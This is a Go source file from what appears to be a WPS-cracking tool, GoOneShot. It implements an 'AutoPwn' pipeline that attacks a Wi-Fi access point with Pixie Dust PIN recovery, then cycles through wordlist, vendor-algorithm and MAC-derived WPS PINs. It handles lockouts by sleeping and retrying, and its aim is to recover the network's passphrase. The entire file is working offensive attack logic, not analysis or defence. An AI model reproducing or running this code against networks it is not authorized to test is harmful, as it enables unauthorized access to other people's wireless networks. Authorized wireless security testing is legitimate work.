package attack

import (
	"time"

	"GoOneShot/internal/ui"
	"GoOneShot/internal/wps"
)

// AutoPwn runs an automatic attack pipeline against one AP:
//
//	1. Pixie Dust (offline PIN recovery from weak nonces)
//	2. OUI-suggested PINs (vendor algorithms matching the MAC)
//	3. The remaining MAC-derived candidate PINs
//
// It stops early on success, on WPS lock, on a no-registrar timeout, or on user
// interrupt — so it never keeps hammering an AP that cannot be cracked this way.
// Returns true if the PSK was recovered.
func (c *Companion) AutoPwn(bssid string, showPixie, pixieForce bool) bool {
	ui.Stepf("Auto mode: phase 1 — Pixie Dust")
	if c.SingleConnection(bssid, "", true, false, showPixie, pixieForce, false) {
		return true
	}
	if c.autoShouldStop() {
		return false
	}

	candidates := c.autoPinCandidates(bssid)
	if len(candidates) == 0 {
		ui.Warnf("No candidate PINs for this device — nothing more to try")
		return false
	}

	c.printCandidateTable(candidates)
	ui.Stepf("Auto mode: phase 2 — trying %d candidate PIN(s)", len(candidates))
	for i, cand := range candidates {
		if Interrupted() {
			return false
		}
		ui.Infof("Candidate %d/%d: %s (%s)", i+1, len(candidates), cand.Pin, cand.Name)
		if c.SingleConnection(bssid, cand.Pin, false, false, false, false, false) {
			return true
		}
		if c.autoShouldStop() {
			return false
		}
	}
	ui.Failf("Auto mode: exhausted all candidate PINs without success")
	return false
}

// tryLikelyPins attempts the vendor-suggested and MAC-derived PINs for a BSSID,
// used as the fast first phase of both auto mode and smart bruteforce. Returns
// true on success; stops early on lock / no-registrar / interrupt (the caller
// inspects c.status to decide whether a blind sweep should still follow).
func (c *Companion) tryLikelyPins(bssid string) bool {
	cands := c.autoPinCandidates(bssid)
	if len(cands) == 0 {
		return false
	}
	ui.Stepf("Trying %d likely PIN(s) before blind bruteforce…", len(cands))
	for i, cand := range cands {
		if Interrupted() {
			return false
		}
		ui.Infof("Likely %d/%d: %s (%s)", i+1, len(cands), cand.Pin, cand.Name)
		if c.SingleConnection(bssid, cand.Pin, false, false, false, false, false) {
			return true
		}
		if c.autoShouldStop() {
			return false
		}
	}
	return false
}

// SetPinList sets extra WPS PIN candidates (from --pinlist or embedded
// defaults) to try before algorithmic candidates in auto / likely-PIN phases.
func (c *Companion) SetPinList(pins []wps.SuggestedPin) {
	c.pinList = pins
}

// autoShouldStop reports whether the auto pipeline must abort after the last
// attempt (locked AP, no registrar / too weak link, or user interrupt). A plain
// wrong-PIN result (WSC_NACK / WPS_FAIL) is not terminal — we move on.
func (c *Companion) autoShouldStop() bool {
	switch c.status.Status {
	case "WPS_LOCKED":
		c.lockouts++
		if c.lockouts > 3 {
			ui.Failf("AP remains locked after 3 waits — aborting")
			return true
		}
		ui.Warnf("AP has WPS locked (wait %d/3) — sleeping 60s…", c.lockouts)
		if !c.sleepInterruptible(60 * time.Second) {
			return true
		}
		c.status.Status = ""
		ui.Infof("Lockout expired — retrying")
		return false
	case "WPS_TIMEOUT":
		ui.Warnf("No WPS registration (weak link or external registrar disabled) — stopping auto attack")
		return true
	}
	return Interrupted()
}

// autoPinCandidates returns a de-duplicated, confidence-ordered list of PINs to
// try. Wordlist PINs (from --pinlist or embedded defaults) come first, followed
// by FTE (ESSID-derived) candidates, OUI-matched algorithms, and remaining
// MAC-derived candidates.
func (c *Companion) autoPinCandidates(bssid string) []wps.SuggestedPin {
	var all []wps.SuggestedPin
	all = append(all, c.pinList...)
	all = append(all, c.gen.GetSuggestedFull(bssid, c.essid)...)

	seen := make(map[string]bool)
	var out []wps.SuggestedPin
	for _, p := range all {
		if p.Pin == "" || seen[p.Pin] {
			continue
		}
		seen[p.Pin] = true
		out = append(out, p)
	}
	return out
}

// printCandidateTable prints a formatted table of PIN candidates with
// confidence levels and reasons.
func (c *Companion) printCandidateTable(pins []wps.SuggestedPin) {
	ui.Rule()
	ui.Infof("PIN Candidates (%d total, sorted by confidence):", len(pins))
	ui.Rule()
	for i, p := range pins {
		conf := p.Confidence
		if conf == "" {
			conf = "MED"
		}
		reason := p.Reason
		if reason == "" {
			reason = "MAC match"
		}
		ui.Infof("  %2d. [%s] %s  %s  (%s)", i+1, conf, p.Pin, p.Name, reason)
	}
	ui.Rule()
}
